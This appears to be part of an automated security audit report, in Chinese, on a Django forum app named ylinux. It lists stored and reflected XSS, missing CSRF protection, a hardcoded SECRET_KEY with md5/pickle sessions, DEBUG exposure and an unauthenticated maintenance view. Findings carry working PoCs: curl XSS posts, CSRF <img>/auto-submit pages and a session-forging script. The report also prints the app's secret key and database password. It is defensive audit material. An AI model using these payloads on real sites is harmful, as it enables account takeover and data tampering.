- **危险点 (sink)**: app/ydata/models.py:198-200 Topic.save_file —— Markdown.convertFile 未传 safe_mode；输出点 templates/wiki/topic.html:54 的 `|safe`
- **影响 (impact)**: 存储型 XSS：任何有发帖权限的普通用户发布一个含原始 HTML 的主题，即可在该主题页面永久植入脚本（影响所有浏览者，含管理员），窃取无 HttpOnly 的会话 Cookie 与 CSRF token，进而接管账号。
- **修复建议**: 1) `Topic.save_file()` 中统一使用 `Markdown(safe_mode='escape', extensions=['fenced_code']).convertFile(...)`（或 `safe_mode='remove'`）；2) 对生成的 body_html 再做 bleach 白名单清洗；3) 输出层去掉 `|safe`；4) 会话 Cookie 加 HttpOnly（app/sessions/middleware.py:37）；5) 把 ymedia/ 目录从 web 根下移出（见 F-002，生成的 .html 文件可直接被下载调试）。

**代码证据**

`app/ydata/models.py:198`

```python
        Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, 
                       output=self.body_html_path, 
                       encoding="utf8", myfilter=ylinux_text_filter)
```

`templates/wiki/topic.html:54`

```python
    {{ topic.body_html|safe }}
```

`app/ydata/forms.py:97`

```python
        text = self.cleaned_data['text'].encode('utf8')
        topic.save_file(text)
```

**漏洞验证 PoC**

**前置条件**：一个已注册且激活的普通账号，且有一个对其开放（catalog.has_access）的 catalog id。

```bash
# 1) 登录
curl -s -c cookies.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 发一个正文为 script 标签的主题
curl -s -b cookies.txt -X POST 'http://<TARGET>/wiki/add/topic/<CATALOG_ID>/' \
  --data-urlencode 'catalog=<CATALOG_ID>' \
  --data-urlencode 'name=xss-topic' \
  --data-urlencode 'markup=markdown' \
  --data-urlencode 'text=<script>alert(document.cookie)</script>' \
  -o /dev/null -w '%{http_code} %{redirect_url}\n'

# 3) 受害者打开新主题（页面里 {{ topic.body_html|safe }}），脚本执行
#    http://<TARGET>/wiki/topic/<NEW_TOPIC_ID>/

# 也可以直接拉出服务端生成的 html 文件（目录列表已开放，见 F-002）
curl -s 'http://<TARGET>/ymedia/ydata/topics/<NEW_TOPIC_ID>.html'
```

**预期效果**：步骤 2 返回 302 到新主题；步骤 3 页面渲染时弹窗/外传 Cookie。

**为什么能绕过**：`Topic.save_file()`（models.py:198-200）调用 `Markdown(extensions=['fenced_code']).convertFile(...)` 时 **未传 safe_mode**（lib/markdown/__init__.py:188 默认 `safe_mode = False`），因此正文中的原始 `<script>` 完整写入 `body_html_path`（.html 文件），而 `templates/wiki/topic.html:54` 用 `{{ topic.body_html|safe }}` 原样输出。`ylinux_text_filter` 只做 `[附件:ID]` 类占位替换，不负责 HTML 转义。

**验证效果**（⚠️ 部分验证，方法: code_review（跨文件核对 Topic.save_file → body_html 文件 → 模板 |safe）；未执行登录后写操作验证）

已核对完整污点链：app/ydata/forms.py:97-98 把 cleaned_data['text'] 交给 topic.save_file()；app/ydata/models.py:198-200 调 Markdown.convertFile 时未传 safe_mode（lib/markdown/__init__.py:188 默认 `safe_mode = False`）；app/ydata/models.py:153-157 body_html_path 指向 ymedia/ydata/topics/<id>.html；templates/wiki/topic.html:54 以 `{{ topic.body_html|safe }}` 输出。已用 http_probe 证实 /ymedia/ 目录列表开放（F-002），生成的 .html 可直接下载。未执行动态 PoC（需登录后 POST，规则禁止写请求）。

![app/ydata/models.py:198-200 无法 safe_mode 的 Markdown.convertFile + templates/wiki/topic.html:54 的 |safe](code_evidence/topic_save_file_no_safe_mode.png（无浏览器截图工具；以源码证据代替，建议人工复核）)

**复核意见**（✅ 复核确认）: 独立复核：app/ydata/models.py:190-200 的 Topic.save_file 先原文落盘 .src，再 `Markdown(extensions=['fenced_code']).convertFile(...)`，全程未传 safe_mode（lib/markdown/__init__.py:188 默认 safe_mode=False），因此正文中的原始 <script> 会被完整写入 body_html_path（:153-157 指向 ymedia/ydata/topics/<id>.html）。app/ydata/forms.py:97-98 与 :126-127 把 cleaned_data['text'] 直接交给 save_file()，与 markup 选择无关；templates/wiki/topic.html:54 以 `{{ topic.body_html|safe }}` 输出（属性里另外还带 view_count 自增副作用，不影响结论）。前置条件（登录 + catalog.has_access）与 add_topic 视图一致。存储型 XSS 成立；未做写操作动态验证。

---

### F-010 · 全站无 CSRF 防护（未启用 CsrfViewMiddleware，写接口可被跨站伪造） `[high]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 受害者已登录 ylinux 并在浏览器中访问攻击者控制的页面；攻击者无需任何账号。

**问题描述**

settings.py 的 MIDDLEWARE_CLASSES 中没有任何 CSRF 中间件（无 django.middleware.csrf.CsrfViewMiddleware，也无旧版 CsrfResponseMiddleware/CsrfMiddleware），全项目只有一个模板写了 `{% csrf_token %}`（无中间件时不报销）。因此所有状态变更接口（manage_topic 删/隐藏主题、editPostAJAX、del_post、admin 管理操作、logout 等）均无 CSRF 防护。更糟的是这些写操作多数同时接受 GET（app/wiki/urls.py:34-38），使 CSRF 可以利用 <img> 零交互完成。已用 http_probe 核对 /account/login/ 渲染出的 POST 表单里确实无 csrfmiddlewaretoken 隐藏域。

- **输入来源 (source)**: 第三方页面发起的隐式请求（受害者浏览器自动携带的会话 Cookie）
- **危险点 (sink)**: settings.py:98-104 MIDDLEWARE_CLASSES 缺少 CsrfViewMiddleware —— 全站写接口（app/wiki/views.py:238 manage_topic、:449 editPostAJAX、:272 del_post 等）无任何 CSRF token 校验
- **影响 (impact)**: 任何站点都能通过自动提交表单伪造受害者已登录会话向 ylinux 发起写操作：删除/隐藏/移入回收站主题（/wiki/topic/<id>/delete/）、删除回复、修改任意回复正文、登出、群发邮件（/admin/user/email2all/、/admin/push_news/）等。这些写路由多数同时接受 GET，CSRF 甚至可用 <img src> 零交互完成。另外登录表单本身也无 token，在存在会话固定/强制登录类缺陷时可被配合利用。
- **修复建议**: 1) 将 `django.middleware.csrf.CsrfViewMiddleware` 加入 MIDDLEWARE_CLASSES（旧版可用 `CsrfResponseMiddleware`）；2) 所有 POST 表单模板加 `{% csrf_token %}`（目前全项目只有 templates/wiki/ajax_add_topic.html:56 一个），AJAX 请求通过 X-CSRFToken 头携带；3) 所有写操作强制 `require_POST`（目前 del_topic/hidden_topic/recycled_topic 等均可用 GET 触发）；4) 会话 Cookie 加 `SameSite=Lax/Strict`；5) 移除 lib/django_xmlrpc/views.py:73 的 csrf_exempt。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`templates/account/login.html:20`

```python
<form action="{% url account:login %}" method="post">
<p><label for="id_username">用户名：</label> <input id="id_username" type="text" name="username" maxlength="30" /></p>
<p><label for="id_password">密码：</label> <input type="password" name="password" id="id_password" /></p>
<p><input id="login_submit" type="submit" value="登录"/></p>
</form>
```

`templates/wiki/ajax_add_topic.html:56`

```python
{% csrf_token %}
```

`app/wiki/views.py:237`

```python
@login_required
def manage_topic (request, id, type=None):
```

**动态观察**

http_probe: GET /account/login/ -> 200，body 中 `<form action="/account/login/" method="post">` 下仅 username/password/submit，无 csrfmiddlewaretoken 隐藏域。

**漏洞验证 PoC**

**前置条件**：受害者已登录 ylinux（存在会话 Cookie），且访问攻击者控制的页面。

**PoC 1（无需表单，纯 GET）**：
```html
<!-- 托管在攻击者站点 -->
<img src="http://<TARGET>/wiki/topic/<VICTIM_TOPIC_ID>/delete/">
```
受害者的 Cookie 会自动随请求发送（Django 1.x 无 SameSite），`manage_topic` 只校验 `topic.user != request.user`，而请求以受害者身份发出 → 主题及全部回复被删除。

**PoC 2（跨站自动提交表单）**：
```html
<form id=f action="http://<TARGET>/wiki/post/<POST_ID>/editAJAX/" method="post" target=_blank>
  <input name=body value="CSRF篡改的内容">
</form>
<script>document.forms[0].submit()</script>
```

**PoC 3（登出）**：`<img src="http://<TARGET>/account/logout/?next=/wiki/index">`

**本次已执行的动态验证**：
```
GET /account/login/ -> 200，渲染出的表单为
  <form action="/account/login/" method="post"> ... </form>
>>> 无 <input type="hidden" name="csrfmiddlewaretoken" ...>，证实 CSRF 中间件未生效（如果启用了 CsrfViewMiddleware，render_to_response 上下文会注入 csrf_token 且需显式 {% csrf_token %}，但中间件缺失本身已由 settings.py 确认）。
```
注：/wiki/topic/<id>/delete/ 的 GET 可达性未实际探测（http_probe 状态变更保护规则拒绝了该路径）；其可 GET 触发由 app/wiki/urls.py:34 路由与 manage_topic 实现（无 request.method 判定）确认。

**验证效果**（⚠️ 部分验证，方法: http_probe（/account/login/ 表单 HTML）+ code_review（settings.py 中间件清单、全项目 csrf 搜索、url 配置））

http_probe: GET /account/login/ -> 200，渲染出的登录表单为 `<form action="/account/login/" method="post">`，仅含 username/password/submit 三个 input，无 csrfmiddlewaretoken 隐藏域；同样与 settings.py:98-104 中 MIDDLEWARE_CLASSES 无 CsrfViewMiddleware 一致。全项目搜 csrf 仅 4 处命中（lib/django_xmlrpc/views.py:50/52/73 的 csrf_exempt、templates/wiki/ajax_add_topic.html:56 的 {% csrf_token %}）。未构造第三方页面做跨站动态验证（需已登录浏览器 + 跨站环境）。

![GET /account/login/ 表单无 csrfmiddlewaretoken；settings.py:98-104 MIDDLEWARE_CLASSES 无 CsrfViewMiddleware](code_evidence/csrf_middleware_missing_and_login_form_no_token.png（无浏览器截图工具；以 http_probe 响应体 + settings.py 证据代替，建议人工复核）)

**复核意见**（✅ 复核确认）: 独立复核：settings.py:98-104 的 MIDDLEWARE_CLASSES 只有 CommonMiddleware + 自研 Session/Auth 中间件，确无 CsrfViewMiddleware（也无 CsrfResponseMiddleware）；全项目搜 csrf 仅 4 处命中（django_xmlrpc 的 csrf_exempt 与 ajax_add_topic.html 的一处 {% csrf_token %}）。我自己 GET /account/login/ 得到 200，表单为 `<form action="/account/login/" method="post">` 且仅 username/password/submit 三个 input，无 csrfmiddlewaretoken 隐藏域。且 app/wiki/urls.py:34-40 的 manage_topic/del_post 路由不区分 HTTP 方法，manage_topic:238-268 无 request.method 判断，故可用 <img> 零交互跨站触发（须以受害者身份，因有 topic.user != request.user 校验）。全站无 CSRF 防护成立；severity high 略偏高但影响面确实覆盖所有写操作，可接受。

---

### F-012 · ylinux_text_filter 未转义 Attachment.name / Topic.name → 存储型 XSS（与 safe_mode 无关的独立根因） `[high]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需登录（上传端 @login_required）+ 对目标 catalog 有发帖权限（catalog.has_access）；需先上传一个恶意文件名附件得到 id；受害者需浏览含该引用的页面。

**问题描述**

app/ydata/models.py 的 ylinux_text_filter 在处理 `[附件:ID]` / `[维科:ID]` / `[图片:ID]` 占位符时，把 Attachment.name、Topic.name 未转义地拼入 HTML 字符串（如 `u'<a href="%s" target="_blank">%s</a>' % (a.get_absolute_url(), a.name)`，未调用 escape）。Attachment.name 就是上传文件名（完全用户可控），Topic.name 是用户可控的主题标题。该 filter 作为 Markdown 转换的 myfilter 被调用，结果存入 body_html 后由模板以 `|safe` 原样输出（templates/wiki/post.html:12）。因此只需上传一个带 payload 文件名的附件，再在正文中写 `[附件:ID]`，即可把任意 HTML 注入到所有浏览该帖的页面。这是与 F-003/F-009（markup/safe_mode 问题）不同的根因：这里即使 safe_mode 生效也无法防护，因为原始 HTML 标签是 filter 自己生成的。

- **输入来源 (source)**: 上传文件名 Attachment.name（req.FILES['single_file'].name）与主题标题 Topic.name
- **危险点 (sink)**: app/ydata/models.py:408、:426、:444 —— Attachment.name / Topic.name 未转义拼接进 HTML 字符串
- **影响 (impact)**: 存储型 XSS：攻击者上传一个文件名包含 HTML/JS 的附件，再在任意主题/回复正文里写入 `[附件:ID]`（或 `[图片:ID]`）。渲染后的 body_html 含未转义的 `<a href="...">payload</a>`，在任何浏览该帖子（包括管理员）的浏览器里执行。同样，:426 处把 Topic.name（普通用户可控的标题）未转义拼入 HTML，亦为同类缺陷。
- **修复建议**: 1) 对拼入 HTML 的所有字段（a.name、t.name、img.name）使用 `django.utils.html.escape()`：`place_html = u'<a href="%s">%s</a>' % (escape(url), escape(obj.name))`；2) 上传时用 `get_valid_filename` 清洗文件名字符集；3) 把 `ylinux_text_filter` 输出的 HTML 再做一次 bleach 白名单清洗；4) 输出层对已清洗结果才用 `|safe`。

**代码证据**

`app/ydata/models.py:408`

```python
                    place_html = u'<a href="%s" target="_blank">%s</a>' % (a.get_absolute_url(), a.name)
```

`app/ydata/models.py:444`

```python
                    place_html = u'<img src="%s" alt="%s"/>' % (img.get_absolute_durl(), img.name)
```

`app/ydata/models.py:426`

```python
                    place_html = u'<a href="%s" target="_blank">%s</a>' % (t.get_absolute_url(), t.name)
```

`app/ydata/models.py:352`

```python
    name = models.TextField('Name')
```

**漏洞验证 PoC**

**前置条件**：任意已登录账号（上传需 @login_required），并有发帖/回帖权限。

```bash
# 1) 登录
curl -s -c c.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 上传一个恶意文件名的附件（得到 attachment id，假定为 42）
printf 'x' > /tmp/f
curl -s -b c.txt -X POST 'http://<TARGET>/ydata/uploadsf/<TOPIC_ID>/' \
  -F 'single_file=@/tmp/f;filename=<img src=x onerror=alert(document.cookie)>'

# 3) 在任意主题/回复正文引用该附件
curl -s -b c.txt -X POST 'http://<TARGET>/wiki/topic/<TOPIC_ID>/replayAJAX/' \
  --data-urlencode 'body=[附件:42]'

# 4) 任何人打开该主题页面（或 GET /wiki/ajax/show_posts/<TOPIC_ID>/）时脚本执行
curl -s 'http://<TARGET>/wiki/ajax/show_posts/<TOPIC_ID>/' | grep 'onerror'
```

**预期效果**：渲染后的 body_html 中出现 `<a href="/ydata/attachment/42/" target="_blank"><img src=x onerror=alert(document.cookie)></a>`，浏览器加载后弹窗。

**验证效果**（⚠️ 部分验证，方法: code_review（完整污点链：上传文件名 → Attachment.name → ylinux_text_filter 拼接 → body_html → 模板 |safe）；未执行登录后写操作验证）

已核对 app/ydata/models.py:408（a.name 拼入 <a>）、:426（t.name）、:444（img.name 拼入 <img alt>）三处均未调用 escape；filter 被作为 Markdown myfilter 使用（models.py:198、:260）；输出点 templates/wiki/post.html:12 用 `|safe`。未执行动态验证（需登录上传 + 发帖，属写操作）。

![app/ydata/models.py:408/426/444 未转义的 name 拼接](code_evidence/ylinux_text_filter_unescaped.png（无浏览器截图工具；以源码证据代替，建议人工复核）)

**复核意见**（— 未复核）: 复核 Agent 未覆盖该发现

---

### F-014 · SECRET_KEY 硬编码在仓库且会话完整性仅用 md5(pickled+KEY) 保护（弱哈希+pickle） `[high]`

- 类别: `crypto` · CWE: `CWE-327` · 置信度: `medium`
- 复核: — 未复核
- 前置条件: 能读取仓库源码；实际会话伪造可行性取决于 SESSION_ENGINE 与会话存储后端（本仓库自定义 sessions 应用把 session 存在 DB）。

**问题描述**

settings.py 中硬编码了 Django SECRET_KEY（注释里还写着 “don't share it with anybody”），而 app/sessions/models.py 直接用它以 md5(pickled + SECRET_KEY) 的方式做会话数据完整性校验，接着又对同一份数据 pickle.loads。密钥写在源码里意味着：任何能访问代码的人都能计算出合法签名，从而伪造会话数据（包含 _auth_user_id/_auth_user_backend），或直接注入恶意 pickle 对象。此外数据库口令也以 '123456' 硬编码（settings.py:49）。

- **输入来源 (source)**: 硬编码凭据（settings.py:79 的 SECRET_KEY）
- **危险点 (sink)**: settings.py:79 硬编码 SECRET_KEY；app/sessions/models.py:18 与 :63 用 md5(pickled + SECRET_KEY) 做完整性校验（非 HMAC），且 :67 对同一份数据 pickle.loads
- **影响 (impact)**: 1) SECRET_KEY 硬编码在仓库中，任何能读到源码的人都能用它推导会话完整标签名；2) 会话完整性仅用 md5(pickled + SECRET_KEY)（非 HMAC），且随后 pickle.loads 对同一份数据反序列化，一旦签过校验即可能反序列化利用；3) 签名算法又是弱哈希 md5，若密钥可猜则可离线构造；4) 签名比较未用常量时间对比，可被时序分测（minor）。
- **修复建议**: 1) 立即轮换 SECRET_KEY，改为从环境变量/密钥管理服务读取；2) 会话完整性改用 `django.utils.crypto.salted_hmac`（HMAC-SHA256）而不是裸 md5(pickled + SECRET_KEY)，并用常量时间对比；3) 不要用 pickle 序列化会话数据，改用 JSON 彻底消除反序列化 RCE；4) 数据库口令 '123456'（settings.py:49）同样应从源码移除并改为强口令。

**代码证据**

`settings.py:78`

```python
# Make this unique, and don't share it with anybody.
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

`app/sessions/models.py:17`

```python
        pickled = pickle.dumps(session_dict)
        pickled_md5 = md5_constructor(pickled + settings.SECRET_KEY).hexdigest()
        return base64.encodestring(pickled + pickled_md5)
```

`app/sessions/models.py:60`

```python
    def get_decoded(self):
        encoded_data = base64.decodestring(self.session_data)
        pickled, tamper_check = encoded_data[:-32], encoded_data[-32:]
        if md5_constructor(pickled + settings.SECRET_KEY).hexdigest() != tamper_check:
            from django.core.exceptions import SuspiciousOperation
            raise SuspiciousOperation, "User tampered with session cookie."
        try:
            return pickle.loads(pickled)
```

**漏洞验证 PoC**

**前置条件**：能读到仓库源码（settings.py 中的 SECRET_KEY）；并且服务端会反序列化客户端可控的 session_data（本仓库的 app/sessions/models.py:encode/get_decoded）。

```python
# 用仓库里公开的 SECRET_KEY 为任意 session 数据生成合法签名（离线）
import base64, hashlib, pickle
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
session = {'_auth_user_id': 1, '_auth_user_backend': 'ylinux.app.account.backends.ModelBackend'}
pickled = pickle.dumps(session)
print(base64.encodestring(pickled + hashlib.md5(pickled + SECRET_KEY).hexdigest()))

# 对比：服务端 get_decoded() 用同样的 md5(pickled + SECRET_KEY) 校验，因此上述 blob 必然通过
```

**预期效果**：签过的 blob 能通过 `get_decoded()` 的散列比较，得到伪造的 session 字典（或直接向 pickle 流注入自定义对象）。

**不确定性（confidence=medium）**：本项目自定义的 sessions 应用把 session 存在数据库表 `ylinux_session` 中，cookie 只携带 session_key，因此直接伪造 cookie 数据不一定可行，需要能写入 session 行或确认 SESSION_ENGINE 选择。SECRET_KEY 硬编码本身是确定的事实。

**验证效果**（⚠️ 部分验证，方法: code_review（settings.py 与 app/sessions/models.py 核实）+ http_probe 间接核实存储代码在运行（受限于无法直接观察会话反序列化））

已核对 settings.py:79 硬编码 SECRET_KEY、:49 硬编码 DB 口令 '123456'；app/sessions/models.py:17-19 encode 与 :60-67 get_decoded 使用 `md5_constructor(pickled + settings.SECRET_KEY)` 作为仅有的完整性保护，并接着 `pickle.loads(pickled)`。http_probe 仅能间接说明应用在运行（GET /account/login/ -> 200，会话由 ylinux.app.sessions.middleware.SessionMiddleware 处理），未能构造合法 session 数据做动态验证（需写入 ylinux_session 表）。

![settings.py:79 SECRET_KEY 硬编码；app/sessions/models.py:17-19、:60-67 md5 完整性校验 + pickle.loads](code_evidence/secret_key_hardcoded.png（无浏览器截图工具；以源码证据代替，建议人工复核）)

**复核意见**（— 未复核）: 复核 Agent 未覆盖该发现

---

### F-001 · 密码重置页面反射型 XSS（key 参数未转义拼接到 HttpResponseForbidden） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无。无需登录、无需任何权限，攻击者只要能诱使受害者访问一个链接即可。

**问题描述**

app/account/views.py 的 password_reset 视图在无法通过 activation_key 找到记录时，用 Python 的 % 字符串格式化把用户完全可控的 URL 路径段 key 直接塞进 HttpResponseForbidden 的原始响应体，没有任何 HTML 转义。urls.py 中的路由正则为 `^password/reset/(?P<key>.+)/$`，因此路径中可出现任意字符（含 `<`、`>`、`'`）。Django 对该端点没有做输出编码，浏览器仍会解析 403 响应体的 HTML，从而执行注入的脚本——这是典型的无认证反射型 XSS。此外该视图在无用户交互依赖的前提下亦可用于钓鱼（在可信域上渲染攻击者 HTML）。

- **输入来源 (source)**: URL 路径参数 key（app/account/urls.py 中 `(?P<key>.+)` 捕获），完全由请求者控制
- **危险点 (sink)**: app/account/views.py:208 return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) —— 未转义的用户输入直接作为 text/html 响应体
- **影响 (impact)**: 在 ylinux 站点源下执行任意 JavaScript：窃取会话/CSRF token、以受害者身份发起操作、篡改页面内容实施钓鱼；由于站点使用自研 Session Cookie，会话窃取可导致账号接管。
- **修复建议**: 1) 使用 django.utils.html.escape() 或 django.template 渲染来输出错误信息：`from django.utils.html import escape; return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % escape(key))`；2) 更好的做法是完全不回显用户输入，只返回静态错误文案；3) 同时用 `HttpResponse(status=403)` 而非直接拼接字符串构造响应，避免把回显当 HTML 解析。

**代码证据**

`app/account/views.py:208`

```python
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/views.py:213`

```python
        return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email)
```

`app/account/urls.py:13`

```python
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

**动态观察**

http_probe: GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403, content-type text/html; body: <h1>错误的 Key ： <script>alert(1)</script> </h1>

**漏洞验证 PoC**

**前置条件**：无需认证，站点可达。

```bash
# 1) 直接用 curl 观察未转义回显（无需浏览器）
curl -s -i 'http://<TARGET>/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/'
# 预期：HTTP/1.1 403 Forbidden
#       <h1>错误的 Key ： <script>alert(1)</script> </h1>

# 2) 浏览器 PoC：把受害者引导到下面这个链接
#    http://<TARGET>/account/password/reset/<script>alert(document.domain)</script>/
#    页面会弹出 alert，证明脚本在 ylinux 站点源内执行
```

**利用链**：由于 403 响应体就是 text/html，浏览器正常解析，`<script>` 会立即执行。若需要绕过 path 规范化（部分代理会对 `<>` 做编码），可使用 `%3Cscript%3E...%3C%2Fscript%3E`，Django URL 解析会先解码再交给视图。

**验证记录（本次实际执行）**：对测试目标已发送上述 GET 请求，返回 403 且 body 为真正的 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`（`<`/`>` 原样保留，未被转义为 `&lt;`），确认 XSS 成立。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET）；同时结合 app/account/urls.py 与 app/account/views.py 的代码核对）

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403，content-type: text/html; charset=utf-8，响应体为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`。脚本标签被原样输出，未被 HTML 转义，浏览器会执行 alert(1)。

![F-001 验证截图](n/a（MEDIUM 级别未强制截图，动态证据见 dynamic_evidence）)

**复核意见**（✅ 复核确认）: 独立复核确认：app/account/views.py:208 用 % 格式化把 key 直接拼进 HttpResponseForbidden 字符串，未调用 escape；app/account/urls.py:13 的路由 `^password/reset/(?P<key>.+)/$` 允许 key 含任意字符。我自行发送 GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 得到 403 且响应体原样为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`（content-type text/html），未转义。无认证、路径可达、输入完全可控，反射型 XSS 成立。注：CVSS 中 UI:R 与「无需交互」表述略有矛盾，severity medium 合理。

---

### F-002 · DEBUG=True 且开放 /ymedia/ 目录列表（信息泄露） `[medium]`

- 类别: `misconfiguration` · CWE: `CWE-489` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无。匿名远程用户即可访问。

**问题描述**

生产部署中 settings.py 硬编码 `DEBUG = True`，并因此在 urls.py 中不条件地注册了 `django.views.static.serve` 路由（带 `show_indexes: True`）。这造成两个后果：（1）任意匿名用户可用 GET /ymedia/ 获取媒体目录的完整目录列表并递归枚举未链接的上传文件；（2）任意异常会渲染 Django 详细调试页面，泄露 URLconf、settings 全部配置、源码路径、SQL 与局部变量。已用只读 GET 实测确认目录列表可访问。

- **输入来源 (source)**: 请求路径 `/ymedia/<path>` 直接映射到 MEDIA_ROOT，攻击者可控 path 与文件名枚举
- **危险点 (sink)**: settings.py:18 DEBUG=True 导致模板/错误页输出去敏失败；urls.py:59-62 在 DEBUG 下自动注册 django.views.static.serve + show_indexes=True，构成无认证目录列表与路径枚举面
- **影响 (impact)**: 1) 媒体目录完整目录树对外可见（/ymedia/ 返回 Index of /），泄露上传文件、主题模板、内部命名与历史文件；2) DEBUG=True 使任意未捕获异常返回完整 Django 调试页面，包含项目源码路径、settings 全部配置（含 SECRET_KEY、数据库口令）、SQL 语句、局部变量（可能包含会话数据）；3) 可用于配合本站的其他上传/反射点完成进一步利用。
- **修复建议**: 1) 生产环境把 `DEBUG = False`（settings.py:18），并用环境变量控制；2) 移除 urls.py:59-63 的 `django.views.static.serve` 调试路由，静态文件交给 Nginx/Apache 处理且不用 `show_indexes=True`；3) 确认 ymedia 上传目录下禁止非脚本/非直执行，并限制目录列表；4) 将 SECRET_KEY、DATABASES 口令从源码移到环境变量，并在配置泄露后轮换。

**代码证据**

`settings.py:18`

```python
DEBUG = True
```

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

**动态观察**

http_probe: GET /ymedia/ -> 200, body 为 "Index of /" 目录列表（robots.txt, bbs/, themes/, images/, js/, 1g1gasset/, ydata/）；GET /nonexistent-page-xyz/ -> 404 Django debug 页，输出了完整 URLconf 列表。

**漏洞验证 PoC**

**前置条件**：无，匿名即可。

```bash
# 1) 目录列表（已实际验证）
curl -s -o /dev/null -w '%{http_code}\n' 'http://<TARGET>/ymedia/'
# → 200，body 为 HTML 的 "Index of /"，列出 robots.txt / bbs/ / themes/ / images/ / js/ / 1g1gasset/ / ydata/

# 2) 继续向下递归，拉取上传目录清单（yupload 下的附件/主题）
curl -s 'http://<TARGET>/ymedia/ydata/'
curl -s 'http://<TARGET>/ymedia/themes/'

# 3) 触发 500 调试页（任意未捕获异常的前端路径）
curl -s -i 'http://<TARGET>/<SOME-ZERO-BUG-PATH>/'
```

**预期效果**：/ymedia/ 返回 200 并列目录；DEBUG 调试页泄露 settings、SQL、traceback。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET（/ymedia/ 与一个不存在路径） + 代码核对（settings.py, urls.py））

GET /ymedia/ -> 200, content-type text/html, body 为 `<h1>Index of /</h1>` 并列出了 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/ 七个目录/文件；同时 GET /nonexistent-page-xyz/ 返回 Django 404 调试页，页面包含完整 URLconf 列表（“Using the URLconf defined in urls, Django tried these URL patterns”）。这证实 DEBUG=True 生效且 show_indexes 生效。

![F-002 验证截图](n/a（MEDIUM 级别未强制截图）)

**复核意见**（✅ 复核确认）: 独立复核：settings.py:18 确为 DEBUG = True；urls.py:59-63 在 DEBUG 下注册 django.views.static.serve 且 show_indexes: True，document_root 为 MEDIA_ROOT。我自己 GET /ymedia/ 得到 200 及 HTML 目录列表（robots.txt, bbs/, themes/, images/, js/, 1g1gasset/, ydata/）；GET /nonexistent-page-xyz/ 得到 404 调试页并泄露完整 URLconf。匿名可达、无需认证、信息泄露成立，severity medium 与影响相符（500 页泄露 settings 需触发未捕获异常，属推论但合理）。

---

### F-005 · /lab/update_post_profile 无认证维护视图：匿名 GET 即可全表重写回复数据 `[medium]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无（匿名远程即可）。仅在部署的 urls.py 包含了 lab 命名空间（代码中确实包含，见 urls.py:31）时可达。

**问题描述**

app/ylab/views.py 的 update_post_profile 是一个维护脚本被直接注册为公开 URL（app/ylab/urls.py:8，并由 urls.py:31 的 `^lab/` include 暴露）。它没有 @login_required 也没有 @permission_required，且接受 GET 请求，遍历全表 Post 并逐条 save()。任何匿名用户只需一个 GET 就能触发全表重写：把每个回复的 updated 改成 created（破坏时间线数据）、重算 touser，并因 Post.save() 里每次重算 Markdown/urlize/smiles 而资源消耗巨大。已用只读 GET 验证 /lab/ 路由确实对外可访问（/lab/time 返回 200）。

- **输入来源 (source)**: 无外部输入；仅需请求 URL `/lab/update_post_profile`（以及 app/ylab/urls.py 暴露的无认证路由）
- **危险点 (sink)**: app/ylab/views.py:37-46 update_post_profile —— 无任何认证/权限装饰器，却执行 `for p in Post.objects.all(): ... p.save()` 全表写操作
- **影响 (impact)**: 1) 数据完整性：未认证用户可反复触发全表重写，把全站所有回复的 updated 置为 created、并重算 touser，时间线/“最新回复”排序与用户引用关系被永久篨改；2) 可用性：每次请求对全表 Post 逐条执行 read→Markdown 重渲染→save，叠加 DEBUG=True 与 SQLite 单写入锁，反复请求很容易把 worker 打满（可作 DoS 放大器）；3) 该模块（app/ylab）看起来是开发草稿代码，不应在生产 URLconf 中暴露。
- **修复建议**: 1) 从生产 URLconf 中移除 app/ylab（开发调试代码）整个 include；若必须保留，至少加 `@permission_required('ydata.edit_topic')` 或更严的超级管理员校验；2) 把数据修复脚本改为 Django management command（`manage.py update_post_profile`）而不是公开视图；3) 所有状态变更操作应只接受 POST 并校验权限（不应用 GET 执行写操作）；4) 使用 `Post.objects.update()` 或分批处理，避免 O(N) 全表 save。

**代码证据**

`app/ylab/views.py:37`

```python
def update_post_profile(req):
    
    posts = Post.objects.all()
    for p in posts:
        if p.parent:
            p.touser = p.parent.user
        else:
            p.touser = p.topic.user
        p.updated = p.created
        p.save()
```

